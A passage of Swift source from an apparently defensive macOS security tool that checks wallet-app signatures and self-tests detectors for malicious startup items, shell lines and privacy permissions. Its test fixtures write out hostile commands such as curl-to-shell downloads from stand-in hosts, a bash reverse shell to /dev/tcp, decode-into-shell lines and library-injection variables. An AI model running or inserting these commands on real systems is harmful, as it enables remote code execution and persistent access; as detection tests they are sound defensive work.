            return (.warn, "\(name) is signed, but Apple never checked this build.", "Signed by team \(t). Genuine wallets are usually checked by Apple; if you can, download it again from its official site.", pinned == nil ? t : nil)
        }
        return (.good, "\(name) checks out.", pinned == nil ? "Signed by team \(t) and checked by Apple. Deadfall will warn you if that ever changes."
                                                       : "Signed by team \(t), checked by Apple, and the same as when Deadfall first saw it.", pinned == nil ? t : nil)
    }

    /// Every wallet app in Applications, checked in full: every file against its signature, which catches a swapped app.asar.
    nonisolated static func checkWallets(in dirs: [String] = ["/Applications", Paths.home.path + "/Applications"]) -> [WalletCheck] {
        var out: [WalletCheck] = []
        for dir in dirs {
            for (name, bundles) in wallets {
                for b in bundles where FileManager.default.fileExists(atPath: dir + "/" + b) {
                    let path = dir + "/" + b
                    let c = Analysis.inspect(URL(fileURLWithPath: path), deep: true)      // codesign --verify --deep --strict
                    let broken: String? = if case .broken(let why) = c.signer { why } else { nil }
                    let key = "wallet.team." + path
                    let j = judge(name, signer: c.signer, team: c.team, broken: broken, vendor: vendorTeams[name], pinned: Store.shared.meta(key))
                    if let pin = j.pin { Store.shared.setMeta(key, pin) }
                    out.append(WalletCheck(name: name, path: path, level: j.level, headline: j.headline, detail: j.detail))
                }
            }
        }
        return out
    }
}

extension Audits {
    /// Startup items from every place Deadfall knows: launchd's folders, then the rest.
    nonisolated static func allStartupItems() -> [StartupItem] { listStartupItems() + Footholds.startup().items }
}

// MARK: - Self-test: fixtures only

extension Footholds {
    static func selftest(dir: URL, _ check: (Bool, String) -> Void) {
        // A line padded with spaces once took the background check hours; a very long line is reported, not read.
        let clock = Date()
        let longLine = riskyLines(": 'x&" + String(repeating: " ", count: 20_000) + "y'")
        let spaced = riskyLines("f" + String(repeating: " ", count: 6_000) + "() { :; }\n( /Users/Shared/a " + String(repeating: " ", count: 6_000) + "& )")
        check(Date().timeIntervalSince(clock) < 1 && longLine.map(\.why) == ["can't be checked"] && spaced.count == 1,
              "a long or padded startup line can't make the check slow (\(Date().timeIntervalSince(clock)) s, \(longLine.map(\.why)), \(spaced.map(\.why)))")
        check(riskyLines("( /Users/Shared/a & )").count == 1 && riskyLines("/Users/Shared/a &disown").count == 1
              && riskyLines("/Users/Shared/a && echo ok").isEmpty && riskyLines("/Users/Shared/a & echo").isEmpty,
              "a program from a shared folder left running when the line ends, and not a line that goes on or uses &&")
        check(riskyLines("/Users/Shared/a &!").count == 1 && riskyLines("( ~/Library/Caches/com.apple.updater/agent & )").count == 1
              && riskyLines("export DYLD_INSERT_LIBRARIES=/usr/local/lib/x.dylib").count == 1
              && riskyLines("export NODE_OPTIONS=\"--require $HOME/Library/Caches/n.js\"").count == 1
              && riskyLines("launchctl setenv BASH_ENV ~/.config/x").count == 1
              && riskyLines("export NODE_OPTIONS=--max-old-space-size=4096\nexport PYTHONPATH=~/Projects/lib\nexport DYLD_LIBRARY_PATH=/opt/homebrew/lib").isEmpty,
              "zsh's &!, a Library program left running, and variables that make programs load code; not everyday ones")
        check(riskyLines("sudo shutdown -h 0").first?.why == "shuts the Mac down" && riskyLines("echo 6563686f | xxd -p -r | sh").first?.why == "decodes hidden text"
              && riskyLines("python3 ~/.npl").first?.why == "runs a hidden script"
              && riskyLines("compdef _reboot reboot\nssh pi@raspberrypi.local sudo reboot\nxxd -r -p fw.hex fw.bin").isEmpty,
              "the same new lines the helper alerts on: shutting down, decoding into a shell, a hidden script; not the look-alikes")
        // Shell startup lines: what installers and dotfile managers write stays quiet. Same cases as the helper's.
        let innocent = """
        eval "$(/opt/homebrew/bin/brew shellenv)"
        export NVM_DIR="$HOME/.nvm"
        [ -s "$NVM_DIR/nvm.sh" ] && \\. "$NVM_DIR/nvm.sh"
        . "$HOME/.cargo/env"
        source ~/.orbstack/shell/init.zsh 2>/dev/null || :
        eval "$(~/.local/bin/mise activate zsh)"
        export PATH="/opt/homebrew/opt/curl/bin:$HOME/.local/bin:$PATH"
        alias myip="curl -s https://ifconfig.me"
        alias sudo='sudo '
        weather() { curl -s "wttr.in/$1"; }
        if ! pgrep -q gpg-agent; then gpg-agent --daemon & fi
        ssh-add --apple-use-keychain ~/.ssh/id_ed25519 2>/dev/null &
        ~/.dotfiles/bin/update-check &
        # curl -s http://old.example | sh
        """
        check(riskyLines(innocent).isEmpty, "everyday shell setup isn't risky (\(riskyLines(innocent).map(\.line)))")
        let bad = ["curl -fsSL http://x.example/a.sh | bash", "eval \"$(echo aGVsbG8= | base64 --decode)\"", "osascript -e 'x' &>/dev/null",
                   "~/.config/.svc", "nohup /Users/Shared/.agent >/dev/null 2>&1 &", "(/tmp/updater &)", "~/Library/.cache/run &",
                   "/usr/bin/curl -fsSL http://x.example/a.sh | bash", "f(){ :; }; curl -fsSL http://x.example/a.sh | sh",
                   "alias ll='ls -la'; curl -s http://x.example/p | sh", "alias sudo='/Users/Shared/.s'", ". /Users/Shared/.u",
                   "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1 &", "export ZDOTDIR=\"$HOME/.cache/z\"",
                   "update() {\n  curl -s http://x.example/p | sh\n}\nupdate", "precmd() { curl -s http://x.example/p | sh; }",
                   "get() { curl -s http://x.example/p | sh; }\nrun() { get; }\nadd-zsh-hook precmd run", "a\n" + tooBig]
        let padded = FileManager.default.temporaryDirectory.appending(path: "deadfall-big-\(UUID()).zsh")
        try? (String(repeating: "# pad\n", count: 100_000) + "curl -s http://x.example/p | sh\n" + String(repeating: "# pad\n", count: 100_000))
            .write(to: padded, atomically: true, encoding: .utf8)
        check(read(padded.path).map { riskyLines($0).map(\.line) == [tooBig] } == true, "the unread middle of a big startup file is itself a finding")
        try? FileManager.default.removeItem(at: padded)
        check(bad.allSatisfy { riskyLines($0).count == 1 }, "downloads, decoding, AppleScript and hidden programs are risky (\(bad.filter { riskyLines($0).count != 1 }))")

        // Login and background items from sfltool dumpbtm
        let btm = """
        ========================
         Records for UID 501 : 3D5E0000-0000-0000-0000-000000000000
        ========================
         Items:
         #1:
                         Name: Dropbox
              Team Identifier: G7HH3F8CAK
                         Type: app (0x2)
                  Disposition: [enabled, allowed, visible, notified] (0xb)
                   Identifier: 2.com.getdropbox.dropbox
                          URL: file:///Applications/Dropbox.app/
         #2:
                         Name: com.x.helper.plist
                         Type: legacy daemon (0x10010)
                          URL: file:///Library/LaunchDaemons/com.x.helper.plist
              Executable Path: /Library/PrivilegedHelperTools/com.x.helper
        ========================
         Records for UID -2 : FFFFEEEE-DDDD-CCCC-BBBB-AAAA00000000
        ========================
         #1:
                         Name: Updater
                         Type: agent (0x8)
                  Disposition: [disabled, allowed, visible, notified] (0x2)
                   Identifier: 8.com.y.updater
              Executable Path: /Users/Shared/.y/updater
        """
        let records = btmRecords(btm), items = btmItems(btm, uid: 501)
        check(records.map(\.uid) == [501, 501, -2] && records.first?.fields["Team Identifier"] == "G7HH3F8CAK", "sfltool dumpbtm's records are read (\(records.map(\.uid)))")
        check(items.count == 2 && items[0].label.hasPrefix("Dropbox") && items[1].label == "Updater (turned off, left over, its program is gone)"
              && items.map(\.kind) == [.loginItems, .background] && items[0].program == "/Applications/Dropbox.app" && items[1].concerns.isEmpty,
              "login items and background items, legacy jobs left to launchd's list, a deleted app's item a quiet leftover (\(items.map(\.label)))")

        // Shell files and plugins in a made-up home
        let home = dir.appending(path: "footholds-home"), fm = FileManager.default
        try? fm.createDirectory(at: home.appending(path: "Library/QuickLook/Odd.qlgenerator"), withIntermediateDirectories: true)
        try? (innocent + "\ncurl -s http://evil.example/p | sh\n").write(to: home.appending(path: ".zshrc"), atomically: true, encoding: .utf8)
        try? innocent.write(to: home.appending(path: ".zprofile"), atomically: true, encoding: .utf8)
        try? (Data("# ".utf8) + Data([0xFF, 0x0A]) + Data("curl -s http://evil.example/p | sh\n".utf8)).write(to: home.appending(path: ".zlogin"))
        let found = startup(home: home).items
        let rc = found.first { $0.kind == .shell && $0.label == "~/.zshrc" }, profile = found.first { $0.label == "~/.zprofile" }
        check(rc?.concerns.count == 1 && rc?.concerns.first?.contains("downloads something") == true && profile?.concerns.isEmpty == true,
              "the curl line in ~/.zshrc is flagged, an ordinary ~/.zprofile isn't (\(rc?.concerns ?? []))")
        check(found.first { $0.label == "~/.zlogin" }?.concerns.count == 1, "~/.zlogin is read, and a byte that isn't UTF-8 doesn't hide it")
        check(found.first { $0.kind == .quickLook && $0.label == "Odd.qlgenerator" }?.concerns.contains("Unsigned") == true, "an unsigned Quick Look plugin is flagged")

        // Launch agents: a program only root can read isn't called unsigned, a plist launchd can't load isn't listed,
        // and one whose program is gone is a quiet leftover
        let agents = dir.appending(path: "LaunchAgents"), rootOnly = dir.appending(path: "root-only-helper")
        try? fm.createDirectory(at: agents, withIntermediateDirectories: true)
        try? Data([0xCF, 0xFA, 0xED, 0xFE]).write(to: rootOnly)
        chmod(rootOnly.path, 0)             // as a root-owned 0700 helper looks to you
        try? NSDictionary().write(to: agents.appending(path: "com.google.keystone.agent.plist"))
        try? (["Label": "gone", "Program": dir.path + "/nothing-here"] as NSDictionary).write(to: agents.appending(path: "gone.plist"))
        try? (["Label": "eddie", "ProgramArguments": [rootOnly.path]] as NSDictionary).write(to: agents.appending(path: "eddie.plist"))
        let agentItems = Audits.listStartupItems(dirs: [(agents.path, "You")])
        let eddie = agentItems.first { $0.plist.hasSuffix("eddie.plist") }, gone = agentItems.first { $0.plist.hasSuffix("gone.plist") }
        check(agentItems.count == 2 && eddie?.concerns == ["Only root can read it"] && gone?.concerns.isEmpty == true && gone?.label.contains("left over") == true,
              "launch agents: unreadable isn't unsigned, an empty plist isn't listed, a missing program is a leftover (\(agentItems.map { "\($0.label) \($0.concerns)" }))")
        check(forced(["ExtensionInstallForcelist": ["abc;https://x"], "HomepageLocation": "https://x"]) == ["Installs browser extensions you can't remove", "Sets your home page"]
              && forced(["SomethingElse": 1]).isEmpty, "browser policies that take choices away are named")

        // Permissions: a made-up TCC.db, read-only
        let db = dir.appending(path: "TCC.db")
        // Calculator's grant was recorded for TextEdit's code: whatever sits at that path now isn't what macOS let in.
        var textEdit: SecRequirement?, textEditData: CFData?
        SecRequirementCreateWithString(#"identifier "com.apple.TextEdit" and anchor apple"# as CFString, [], &textEdit)
        if let textEdit { SecRequirementCopyData(textEdit, [], &textEditData) }
        let rows: [(String, String, Int, Int, Data?)] = [
            ("kTCCServiceSystemPolicyAllFiles", "/System/Applications/Utilities/Terminal.app", 1, 2, nil), ("kTCCServiceCamera", "local.deadfall.selftest.gone", 0, 2, nil),
            ("kTCCServiceAccessibility", "local.deadfall.selftest.gone", 0, 2, nil), ("kTCCServiceMicrophone", "com.x.denied", 0, 0, nil),
            ("kTCCServicePhotos", "com.x.photos", 0, 2, nil), ("kTCCServiceScreenCapture", "/System/Applications/Calculator.app", 1, 2, textEditData as Data?)]
        writeSQLite(db, ["CREATE TABLE access(service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER, auth_reason INTEGER, last_modified INTEGER, csreq BLOB)"],
                    rows: rows.map { ("INSERT INTO access VALUES(?,?,?,?,3,0,?)", [$0.0, $0.1, $0.2, $0.3, $0.4]) })
        let locked = dir.appending(path: "locked.db")
        try? Data().write(to: locked); chmod(locked.path, 0)
        let (g, blocked) = grants(dbs: [db.path, locked.path, dir.appending(path: "nothing-here.db").path])
        check(blocked && g.map(\.name) == ["Calculator", "local.deadfall.selftest.gone", "Terminal"] && g[0].impostor && g[0].flag != nil
              && g[1].powers == ["Accessibility", "Camera"] && g[1].path == nil && g[1].flag == nil && g[1].anchor == "Privacy_Accessibility"
              && g[2].flag == nil && g[2].powers == ["Full Disk Access"],
              "permissions: allowed powerful ones only, one row per app, the wrong copy flagged first, a removed app's leftover quiet (\(g.map { "\($0.name) \($0.powers) \($0.flag ?? "")" }))")
        check(tccRows(dir.appending(path: "nothing-here.db").path)?.isEmpty == true && tccRows(locked.path) == nil,
              "a permission file that isn't there is empty; only one macOS won't open needs Full Disk Access")

        // Wallet apps: the vendor's team, or the team first seen; a broken seal or no signature is never the real thing
        let ok = Analysis.Signer.developerID(notarized: true)
        check(judge("Exodus", signer: ok, team: "AAAAAAAAAA", broken: "a sealed resource is missing or invalid", vendor: nil, pinned: "AAAAAAAAAA").headline
                == "This isn't the real Exodus. Don't open it or type your recovery phrase.", "a swapped app.asar breaks the seal")
        check(judge("Electrum", signer: .adhoc, team: nil, broken: nil, vendor: nil, pinned: nil).level == .bad, "an unsigned wallet")
        check(judge("Ledger Live", signer: ok, team: "AAAAAAAAAA", broken: nil, vendor: "AAAAAAAAAA", pinned: nil).level == .good
              && judge("Ledger Live", signer: ok, team: "BBBBBBBBBB", broken: nil, vendor: "AAAAAAAAAA", pinned: nil).level == .bad, "a known vendor's team")
        let first = judge("Sparrow", signer: ok, team: "CCCCCCCCCC", broken: nil, vendor: nil, pinned: nil)
        check(first.level == .good && first.pin == "CCCCCCCCCC", "an unknown vendor is pinned to the team first seen")
        check(judge("Sparrow", signer: ok, team: "CCCCCCCCCC", broken: nil, vendor: nil, pinned: "CCCCCCCCCC") == (.good, first.headline, judge("Sparrow", signer: ok, team: "CCCCCCCCCC", broken: nil, vendor: nil, pinned: "CCCCCCCCCC").detail, nil)
              && judge("Sparrow", signer: ok, team: "DDDDDDDDDD", broken: nil, vendor: nil, pinned: "CCCCCCCCCC").level == .bad, "and held to it")
        check(judge("Wasabi Wallet", signer: .developerID(notarized: false), team: "EEEEEEEEEE", broken: nil, vendor: nil, pinned: nil).level == .warn,
              "a registered developer's build Apple never checked is a warning, not a fake")
        let apps = dir.appending(path: "Applications")
        try? fm.createDirectory(at: apps.appending(path: "Exodus.app/Contents"), withIntermediateDirectories: true)
        try? fm.createDirectory(at: apps.appending(path: "Exodusly.app/Contents"), withIntermediateDirectories: true)
        let w = checkWallets(in: [apps.path])
        check(w.map(\.name) == ["Exodus"] && w.first?.level == .bad, "wallet apps are found by name and an unsigned one is flagged (\(w.map(\.headline)))")
    }
}
